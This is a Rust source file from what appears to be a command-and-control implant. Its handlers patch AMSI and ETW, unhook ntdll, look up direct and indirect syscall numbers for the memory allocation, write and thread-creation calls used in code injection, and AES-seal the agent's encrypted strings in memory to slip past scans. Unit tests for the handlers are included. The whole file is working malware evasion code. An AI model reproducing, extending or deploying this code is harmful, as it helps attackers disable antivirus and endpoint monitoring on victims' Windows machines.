// src/agent/handlers/evasion.rs - AMSI, ETW, ntdll unhook, syscall diagnostics

use super::{DispatchResult, AgentAction, wrap_result};
use crate::agent::syscalls;
use crate::strcrypt_rt;
use strcrypt::aes_str;

pub(crate) fn handle_patch_amsi() -> DispatchResult {
    wrap_result(crate::agent::evasion::patch_amsi())
}

pub(crate) fn handle_patch_etw() -> DispatchResult {
    wrap_result(crate::agent::evasion::patch_etw())
}

pub(crate) fn handle_unhook_ntdll() -> DispatchResult {
    wrap_result(crate::agent::evasion::unhook_ntdll())
}

pub(crate) fn handle_patch_all() -> DispatchResult {
    let mut results = Vec::new();
    match crate::agent::evasion::patch_amsi() {
        Ok(msg) => results.push(format!("[+] {}", msg)),
        Err(e) => results.push(format!("{}: {}", aes_str!("[-] AMSI"), e)),
    }
    match crate::agent::evasion::patch_etw() {
        Ok(msg) => results.push(format!("[+] {}", msg)),
        Err(e) => results.push(format!("{}: {}", aes_str!("[-] ETW"), e)),
    }
    match crate::agent::evasion::unhook_ntdll() {
        Ok(msg) => results.push(format!("[+] {}", msg)),
        Err(e) => results.push(format!("{}: {}", aes_str!("[-] Unhook"), e)),
    }
    DispatchResult::Reply(results.join("\n"), String::new(), 0, AgentAction::None)
}

pub(crate) fn handle_syscall_check() -> DispatchResult {
    let mut lines = Vec::new();
    // Syscall numbers and gadgets only exist on Windows; on other OSes
    // every lookup below reports NOT FOUND, so say why up front.
    #[cfg(not(target_os = "windows"))]
    lines.push(aes_str!("[i] Direct syscalls are Windows-only; all lookups below will report NOT FOUND on this OS."));
    // Surface the build-time syscall-mode flag so operators can see which
    // mode this build selected (the nt_* wrappers take the matching
    // `indirect` argument when used). try_load: a binary without a valid
    // embedded config (unit tests) must report unknown, not exit.
    let mode = match crate::agent::config::try_load() {
        Some(c) if c.indirect_syscalls => aes_str!("indirect (gadget jmp)"),
        Some(_) => aes_str!("direct"),
        None => aes_str!("unknown (no embedded config)"),
    };
    lines.push(format!("{}: {}", aes_str!("Build syscall mode"), mode));
    let names = [
        aes_str!("NtAllocateVirtualMemory"), aes_str!("NtProtectVirtualMemory"),
        aes_str!("NtWriteVirtualMemory"), aes_str!("NtCreateThreadEx"),
    ];
    for name in &names {
        let ssn = unsafe { syscalls::win::get_syscall_number(name.as_str()) };
        lines.push(format!("{}: {}", name, ssn.map(|n| format!("{} 0x{:X}", aes_str!("SSN"), n)).unwrap_or_else(|| aes_str!("NOT FOUND"))));
    }
    let gadget = unsafe { syscalls::win::find_syscall_gadget() };
    lines.push(format!("{}: {}", aes_str!("Syscall gadget"), gadget.map(|p| format!("0x{:X}", p as usize)).unwrap_or_else(|| aes_str!("NOT FOUND"))));

    // Gap-2 diagnostic: report .text section location
    if let Some((base, size)) = crate::agent::evasion::agent_text_section() {
        lines.push(format!("{}  base=0x{:X}  size={} {}", aes_str!(".text section:"), base as usize, size, aes_str!("bytes")));
    } else {
        lines.push(aes_str!(".text section:  not found"));
    }

    DispatchResult::Reply(lines.join("\n"), String::new(), 0, AgentAction::None)
}

// ── AES-256 string vault seal/open (operator window) ────────────────
//
// Commands:
// evasion:encrypt_heap_aes - generates a fresh key+nonce, seals the
// string vault IN PLACE, holds the seal for a bounded operator
// inspection window, then reopens automatically and reports how many
// cached strings were protected. The key material is kept in a
// module-level Mutex so the paired decrypt command can reopen early.
//
// evasion:decrypt_heap_aes - retrieves the stored key+nonce and opens
// the vault immediately (skipping the rest of the window).
//
// Both commands operate on the strcrypt string vault (see
// strcrypt_rt::seal_cache): every cached plaintext string is AES-256
// encrypted IN PLACE. This replaces the historical process-heap walk,
// which killed or wedged the agent whenever it raced the multi-threaded
// Tokio runtime.
//
// CRITICAL: the vault may NEVER stay sealed after a handler returns.
// While sealed, every aes_str! use in every thread spins on the SEALED
// barrier, so the ack reply and all subsequent commands would deadlock
// (the sleep mask is safe only because it opens the vault in the same
// breath as the seal). That is why encrypt_heap_aes reopens after a
// bounded window instead of staying sealed until the decrypt command.

use std::sync::Mutex;

static HEAP_AES_STATE: Mutex<Option<([u8; 32], [u8; 12])>> = Mutex::new(None);

/// How long encrypt_heap_aes holds the seal before reopening. Bounded so
/// an operator gets a real memory-scan window while the agent is dormant,
/// but the agent can never deadlock if the paired decrypt never arrives.
const VAULT_SEAL_WINDOW: std::time::Duration = std::time::Duration::from_secs(15);

pub(crate) fn handle_encrypt_heap_aes() -> DispatchResult {
    use rand::{rngs::OsRng, RngCore};
    use zeroize::Zeroize;

    let mut key   = [0u8; 32];
    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut key);
    OsRng.fill_bytes(&mut nonce);

    let n = crate::strcrypt_rt::seal_cache(&key, &nonce);

    // Store key material for the paired decrypt command. The mutex is
    // ALSO the reopen serializer: whoever clears the slot performs the
    // one allowed open_cache for this seal (see below).
    let stored = if let Ok(mut guard) = HEAP_AES_STATE.lock() {
        *guard = Some((key, nonce));
        true
    } else {
        false
    };
    if !stored {
        // Lock poisoned - reopen immediately so we don't leave the vault
        // sealed without a stored key (a sealed vault deadlocks the ack).
        let _ = crate::strcrypt_rt::open_cache(&key, &nonce);
        key.zeroize();
        nonce.zeroize();
        return DispatchResult::Reply(
            String::new(),
            aes_str!("key store mutex poisoned; vault re-opened"),
            1,
            AgentAction::None,
        );
    }

    // Hold the seal for the operator inspection window. While sealed the
    // agent is deliberately dormant: every aes_str! use spins on the
    // barrier, so no command can be dispatched until we reopen.
    std::thread::sleep(VAULT_SEAL_WINDOW);

    // Reopen ONLY if the paired decrypt command hasn't already done it:
    // the slot still holding our key means the vault is still sealed with
    // our material. Holding the mutex across open_cache serializes
    // against handle_decrypt_heap_aes.
    if let Ok(mut guard) = HEAP_AES_STATE.lock() {
        if guard.as_ref().map(|(k, n2)| *k == key && *n2 == nonce).unwrap_or(false) {
            let _ = crate::strcrypt_rt::open_cache(&key, &nonce);
            *guard = None;
        }
    }

    key.zeroize();
    nonce.zeroize();

    DispatchResult::Reply(
        format!(
            "{} {} {}{}{}",
            aes_str!("[+] AES-256 string vault:"),
            n,
            aes_str!("cached strings sealed for "),
            15,
            aes_str!("s and restored"),
        ),
        String::new(), 0, AgentAction::None,
    )
}

pub(crate) fn handle_decrypt_heap_aes() -> DispatchResult {
    use zeroize::Zeroize;

    let state = match HEAP_AES_STATE.lock() {
        Ok(g) => g.clone(),
        Err(_) => return DispatchResult::Reply(
            String::new(), aes_str!("key store mutex poisoned"), 1, AgentAction::None,
        ),
    };

    let (mut key, mut nonce) = match state {
        Some(kn) => kn,
        None => return DispatchResult::Reply(
            String::new(),
            aes_str!("no AES key stored — run evasion:encrypt_heap_aes first"),
            1,
            AgentAction::None,
        ),
    };

    // Serialize with encrypt_heap_aes's timed reopen: both sides hold
    // HEAP_AES_STATE across open_cache, and whoever clears the slot did
    // the one allowed open for this seal.
    let n = if let Ok(mut guard) = HEAP_AES_STATE.lock() {
        let opened = crate::strcrypt_rt::open_cache(&key, &nonce);
        *guard = None;
        opened
    } else {
        return DispatchResult::Reply(
            String::new(),
            aes_str!("key store mutex poisoned"),
            1,
            AgentAction::None,
        );
    };

    // Zeroize key material after use.
    key.zeroize();
    nonce.zeroize();
    if let Ok(mut guard) = HEAP_AES_STATE.lock() {
        *guard = None;
    }

    DispatchResult::Reply(
        format!("{} {} {}", aes_str!("[+] AES-256 string vault:"), n, aes_str!("cached strings restored")),
        String::new(), 0, AgentAction::None,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn patch_all_returns_three_results() {
        match handle_patch_all() {
            DispatchResult::Reply(output, _, 0, _) => {
                // On non-Windows, all three return "Windows only" errors
                let lines: Vec<&str> = output.lines().collect();
                assert_eq!(lines.len(), 3, "patch_all should produce exactly 3 result lines");
            }
            _ => panic!("Expected Reply"),
        }
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn patch_amsi_not_windows() {
        match handle_patch_amsi() {
            DispatchResult::Reply(_, err, 1, _) => {
                assert!(err.contains("Windows only"));
            }
            _ => panic!("Expected Windows only error"),
        }
    }

    #[test]
    fn syscall_check_includes_text_section_line() {
        // The fn must never exit or panic on Linux: the build-mode line
        // reads the embedded config via try_load (None in test binaries).
        match handle_syscall_check() {
            DispatchResult::Reply(output, _, 0, _) => {
                assert!(output.contains(".text section:"), "should include Gap-2 .text location");
                assert!(output.contains("Build syscall mode:"), "should include the build syscall-mode line");
                #[cfg(not(target_os = "windows"))]
                {
                    // A-25 preamble explains the NOT FOUND lines on Linux.
                    assert!(output.contains("Direct syscalls are Windows-only"),
                        "linux build must print the Windows-only preamble");
                    // No embedded config in the test binary: unknown, and
                    // crucially the process survived to assert at all.
                    assert!(output.contains("unknown (no embedded config)"),
                        "test binary has no embedded config");
                }
            }
            _ => panic!("Expected Reply"),
        }
    }

    #[test]
    fn decrypt_heap_aes_without_encrypt_returns_error() {
        // Clear any state left by other tests
        if let Ok(mut g) = HEAP_AES_STATE.lock() { *g = None; }
        match handle_decrypt_heap_aes() {
            DispatchResult::Reply(_, err, 1, _) => {
                assert!(err.contains("no AES key stored"));
            }
            _ => panic!("Expected error reply"),
        }
    }
}